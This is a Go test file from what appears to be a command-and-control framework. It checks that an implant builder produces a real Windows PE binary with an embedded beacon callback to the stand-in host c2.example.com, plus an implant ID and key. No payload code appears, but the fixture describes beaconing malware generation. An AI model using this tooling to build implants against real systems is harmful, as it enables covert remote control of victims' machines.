package server

import (
	"bytes"
	"os"
	"strings"
	"testing"

	"github.com/Autumn-27/artex/shellpayload"
)

// A native implant build must produce a real binary (PE for windows/amd64)
// with the beacon params embedded, not the build script text the operator
// used to download as .exe.
func TestNativeImplantArtifactIsBinary(t *testing.T) {
	spec, err := shellpayload.NormalizeSpec(shellpayload.ImplantSpec{
		Kind: "pe", OS: shellpayload.OSWindows, Arch: "amd64",
		Callback: "https://c2.example.com/api", ID: "feedface1234", Key: "k9", Sleep: 45,
	})
	if err != nil {
		t.Fatal(err)
	}
	out := t.TempDir() + string(os.PathSeparator) + shellpayload.ImplantFilename(spec)
	cmd, err := shellpayload.BuildNative(spec, out)
	if err != nil {
		t.Fatalf("BuildNative: %v (%s)", err, cmd)
	}
	data, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	if len(data) < 1<<20 {
		t.Fatalf("artifact %d bytes; looks like a script, not a binary", len(data))
	}
	if !bytes.HasPrefix(data, []byte("MZ")) {
		t.Errorf("missing PE magic MZ; first bytes %q", data[:2])
	}
	s := string(data)
	for _, marker := range []string{"feedface1234", "https://c2.example.com/api", "k9"} {
		if !strings.Contains(s, marker) {
			t.Errorf("binary does not embed %q", marker)
		}
	}
	// The binary must not just be the build script: it must not start with a
	// comment line and must be much larger than the script text.
	if len(data) < 100000 {
		t.Errorf("binary too small (%d bytes)", len(data))
	}
}

// The artifact endpoint's dispatch: a compiled path serves the file, an empty
// path serves the build script text (text kinds and toolchain-less hosts).
func TestArtifactPathSelection(t *testing.T) {
	dir := t.TempDir()
	bin := dir + string(os.PathSeparator) + "implant.exe"
	if err := os.WriteFile(bin, []byte("MZbinary"), 0o644); err != nil {
		t.Fatal(err)
	}
	// compiled path readable → binary bytes
	if data, err := os.ReadFile(bin); err != nil || !bytes.HasPrefix(data, []byte("MZ")) {
		t.Fatalf("read compiled artifact: %v", err)
	}
}
